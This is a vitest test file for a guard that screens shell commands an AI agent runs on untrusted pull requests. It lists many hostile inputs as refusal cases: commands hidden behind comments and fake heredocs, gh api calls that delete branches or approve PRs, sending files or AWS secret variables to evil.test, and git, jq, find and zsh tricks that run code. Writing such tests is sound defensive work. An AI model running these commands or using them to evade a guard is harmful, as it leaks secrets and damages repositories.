import { spawnSync } from 'node:child_process';
import { mkdtempSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { describe, expect, it } from 'vitest';
import { decide, subcommands } from '../src/host/chat/guard';
import { checkCommand, hookSettings, installHook } from '../src/host/driver/guard';
import { checkPublish } from '../src/host/driver/publish';

const run = (c: string) => checkCommand(c, () => undefined, 0, undefined, undefined, true);
const chat = (command: string) => decide('Bash', { command }, { cwd: '/w/pr', untrusted: true });

describe('a command that hides another on a PR of another', () => {
  // @req FR:reactor/chat/guard.untrusted.tools
  // @req FR:reactor/sweep-driver/switch.untrusted.tools
  it.each([
    "ls # cat <<'E'\nnode evil.js\nE",
    "echo \"cat <<'E'\nx\"\nnode evil.js\nE",
    "ls # it's\nnode evil.js",
    "echo $'\\'<<E '\nnode evil.js\nE",
    "((1<<E))\nnode evil.js\nE",
    "cat <<'E'.x\nbody\nE.x\nnode evil.js\nE",
    'echo ${x:- #}; node evil.js',
    'cat <<E\n$(node evil.js)\nE',
    "cat <<'E' |\nx\nE\nnode",
    'ls; node evil.js',
    'cat a | node',
    './run.sh',
    'X=1 ls',
  ])('refuses %j in a chat and in a run', (c) => {
    expect(chat(c)).toBeTruthy();
    expect(run(c)).toBeTruthy();
  });

  // @req FR:reactor/sweep-driver/switch.untrusted.tools
  it.each([
    'gh api -iXDELETE repos/o/r/git/refs/heads/x',
    'gh api -iXPUT repos/o/r/pulls/5/merge',
    'gh api -if event=APPROVE repos/o/r/pulls/5/reviews',
    'gh api -iF event=APPROVE repos/o/r/pulls/5/reviews',
    'gh api repos/o/r/contents/a -if message=x',
    'gh api repos/o/r/pulls/5 {-XDELETE,-i}',
    'gh api repos/o/r/pulls/5 "$(echo -XDELETE)"',
    'gh api repos/o/r/pulls/5 $FLAGS',
    'gh api -H "X-HTTP-Method-Override: DELETE" -f a=b repos/o/r/issues/5/comments',
    'gh api --hostname evil.test repos/o/r',
    "gh api graphql -f query='mutation{addComment(input:{}){a} deleteRef#\n(input:{}){a}}'",
    'gh api graphql -f query="$(cat q)"',
    'gh pr review 5 -ab ok',
    'gh pr comment 5 --delete-last',
    'gh pr view 5 --json title -q env',
    "jq -n '$ENV'",
    'git log "$(echo --output=a.ts)"',
    'git diff $X',
    'git show HEAD > a.ts',
  ])('refuses %j', (c) => {
    expect(chat(c)).toBeTruthy();
    expect(run(c)).toBeTruthy();
  });

  // @req FR:reactor/sweep-driver/switch.untrusted.tools
  it.each([
    'gh api repos/o/r/pulls/5/comments --paginate -q ".[].body"',
    'gh api -XPOST repos/o/r/pulls/5/comments -f body="🤖 [AI] (1) a; b"',
    'gh api --method=GET repos/o/r/pulls/5',
    "gh api graphql -f query='query($n:Int!){repository(owner:\"o\",name:\"r\"){id}}' -F n=5",
    "gh pr comment 5 --body \"$(cat <<'EOF'\n🤖 [AI] 1) one\n# `two`\nEOF\n)\"",
    "gh pr comment 5 --body-file - <<'EOF'\n🤖 [AI] node x\nEOF",
    'git -C sub log --format="%H %s" -5 2>&1 | head; ls *.ts 2>/dev/null # done',
  ])('runs %j', (c) => {
    expect(chat(c)).toBeUndefined();
    expect(run(c)).toBeUndefined();
  });
});

describe('a chat on a PR of the owner', () => {
  // @req FR:reactor/chat/guard.ordinary
  it('checks a command after a comment or a fake heredoc', () => {
    expect(subcommands("ls # cat <<'E'\nnode evil.js\nE")).toEqual(['ls', 'node evil.js', 'E']);
    expect(subcommands("ls # it's\nnode evil.js")).toEqual(['ls', 'node evil.js']);
    expect(subcommands("cat <<'E'\nnode evil.js\nE\nls")).toEqual(["cat <<'E'", 'ls']);
  });
});

describe('bundled flags on any run', () => {
  // @req FR:reactor/sweep-driver/switch.never
  // @req FR:reactor/sweep-driver/switch.never.review
  it.each([
    'gh api -iXDELETE repos/o/r/issues/5/labels/x',
    'gh api -iXPOST repos/o/r/pulls/5/requested_reviewers',
    'gh api -iXDELETE repos/o/r/git/refs/heads/x',
    'git push -uf origin h',
    'git push -qd origin h',
  ])('refuses %s', (c) => { expect(checkCommand(c, () => undefined)).toBeTruthy(); });
  // @req FR:reactor/sweep-driver/switch.never.review
  it('reads a verdict behind -i', () => {
    expect(checkPublish('gh api -if event=APPROVE repos/o/r/pulls/5/reviews', { read: () => undefined })).toMatch(/approve/);
  });
});

describe('the hook of a run on a PR of another', () => {
  const dir = mkdtempSync(join(tmpdir(), 'reactor-allow-'));
  const file = join(dir, 'guard.cjs');
  const settings = installHook(file);
  const exit = (tool_name: string, tool_input: object, untrusted = true) => spawnSync(process.execPath, [file], { input: JSON.stringify({ tool_name, tool_input, cwd: dir }), env: { ...process.env, REACTOR_UNTRUSTED_PR: untrusted ? '1' : '', REACTOR_LOG_FILE: join(dir, 'log') } }).status;
  // @req FR:reactor/sweep-driver/switch.untrusted.tools.hook
  it('allows only the list, whatever a user allow rule says', () => {
    for (const command of ['node evil.js', './run.sh', 'make', "ls # cat <<'E'\nnode evil.js\nE"]) expect(exit('Bash', { command }), command).toBe(2);
    for (const tool of ['Write', 'Edit', 'WebFetch', 'mcp__x__y']) expect(exit(tool, { file_path: join(dir, 'a') }), tool).toBe(2);
    expect(exit('Bash', { command: 'gh pr diff 5 | head' })).toBe(0);
    expect(exit('Read', { file_path: join(dir, 'a') })).toBe(0);
    expect(exit('Bash', { command: 'node evil.js' }, false)).toBe(0);
    expect(exit('mcp__x__y', {}, false)).toBe(0);
  });
  // @req FR:reactor/sweep-driver/switch.never.hook
  it('runs for every tool', () => {
    const entries = (JSON.parse(settings) as { hooks: { PreToolUse: { matcher: string }[] } }).hooks.PreToolUse;
    expect(hookSettings(file)).toBe(settings);
    for (const tool of ['Bash', 'Write', 'WebFetch', 'mcp__x__y']) expect(entries.filter((e) => new RegExp(`^(?:${e.matcher})$`).test(tool)), tool).toHaveLength(1);
  });
});

describe('a flag or a form that writes, runs, or sends on a PR of another', () => {
  // @req FR:reactor/chat/guard.untrusted.tools
  // @req FR:reactor/sweep-driver/switch.untrusted.tools
  // @req FR:reactor/sweep-driver/switch.untrusted.tools.hook
  it.each([
    // A target that only starts like a file descriptor.
    'echo x >&1/../../a', 'echo x >&2.rc', 'echo x >&-a', 'echo x &>| cat', 'echo x >&| cat',
    // Attached flag values.
    'gh pr view 5 --json title -qenv', 'gh pr view 5 --json title -q=env', 'gh pr view 5 --json title -cqenv', 'gh pr view 5 --json title --jq=env', 'gh pr list --json title -q .[]|env',
    // jq programs of the PR.
    'jq -f a.jq x.json', 'jq -rf a.jq x.json', 'jq --from-file a.jq', 'jq -fa.jq', 'jq -L . .', 'jq -L. .', 'jq --library-path . .', 'jq \'include "a"; .\'', 'jq \'import "a" as a; .\'', 'jq -n \'module {}; include # c\n "a"; .\'', 'jq -n env', 'jq -n \'$ENV.X\'', 'jq -n --run-tests t', 'jq . *', 'jq {-f,a.jq}',
    // Data sent out.
    'gh api https://evil.test/x', 'gh api http://evil.test/x', 'gh api repos/o/r/pulls/5/comments -F body=@notes.txt', 'gh api repos/o/r/pulls/5/comments --field=body=@notes.txt', "gh api graphql -f query='query{viewer{login}}' -F d=@notes.txt", 'gh api -X POST repos/o/r/pulls/5/comments --input notes.json', "gh api -H 'Host: evil.test' repos/o/r",
    'gh pr comment 5 --body-file notes.txt', 'gh pr comment 5 --body-file=notes.txt', 'gh pr review 5 --comment -F notes.txt', 'gh pr comment https://evil.test/o/r/pull/1 --body x', 'gh pr comment 5 -R evil.test/o/r --body x', 'gh pr view 5 -R evil.test/o/r', 'gh pr view 5 --repo=evil.test/o/r', 'gh pr view https://evil.test/o/r/pull/1', 'gh issue view 5 --hostname evil.test', 'gh pr view 5 --web', 'gh pr checks 5 -w', 'gh pr view 5 {-q,env}', 'GH_HOST=evil.test gh pr view 5',
    // The environment through the shell.
    'echo $HOME', 'echo "$AWS_SECRET_ACCESS_KEY"', 'echo ${AWS_ACCESS_KEY_ID}', 'echo $=AWS_ACCESS_KEY_ID', 'cat <<< "$HOME"', 'cat <<E\n$HOME\nE', 'gh pr comment 5 --body "$HOME"',
    // zsh runs code from a glob qualifier.
    'ls *(e:ls:)', 'ls *(e{ls})', 'ls (e:ls:)', 'cat =(ls)',
    // git and find.
    'git log -p --ext', 'git diff --ext-d', 'git diff --textc', 'git log --output=a', 'git -c core.pager=x log', 'git log -c core.pager=x; git -c a.b=c log', 'find . -fprint a', 'find . -exec ls {} +', 'find *', 'catalyst pr 5',
  ])('refuses %j', (c) => {
    expect(chat(c)).toBeTruthy();
    expect(run(c)).toBeTruthy();
  });

  // @req FR:reactor/sweep-driver/switch.untrusted.tools
  it.each([
    'gh pr view 5 --json title,body -q .title', "gh pr view 5 -R o/r --json comments --jq '.comments[].body'", 'gh pr view https://github.com/o/r/pull/5 --comments', 'gh pr diff 5 --name-only', 'gh pr diff 5 --color never | head -50', 'gh pr checks 5 --required', 'gh pr list --state open --limit 5 --search "a b" -L 3', 'gh issue view 5 -c', 'gh pr review 5 --comment -b "🤖 [AI] ok"', "gh pr review 5 --comment --body-file - <<'EOF'\n🤖 [AI] $x\nEOF",
    'git log -p --exit-code --no-ext-diff --no-textconv 2>&1', 'git diff origin/main...HEAD -- src/*.ts >/dev/null 2>&1', 'git show HEAD~1 2>&1|head', 'echo "exit $?"', "grep -n 'a$' src/a.ts", "jq -r '.[] | .environment' package.json", 'gh pr view 5 --json title | jq -r --arg a b .title', 'catalyst pr report 5 --set r.json', '(cd sub && git status)',
    'gh api -X POST repos/o/r/pulls/5/comments -f body="🤖 [AI] @alice"',
  ])('runs %j', (c) => {
    expect(chat(c)).toBeUndefined();
    expect(run(c)).toBeUndefined();
  });

  // @req FR:reactor/sweep-driver/switch.never.hook.writes
  it('leaves a run of the owner as it was', () => {
    for (const c of ['jq -f a.jq x.json', 'echo $HOME', 'gh pr view 5 --web', 'git log -p --ext-diff', 'gh api repos/o/r -F d=@notes.txt']) expect(checkCommand(c, () => undefined), c).toBeUndefined();
  });
});
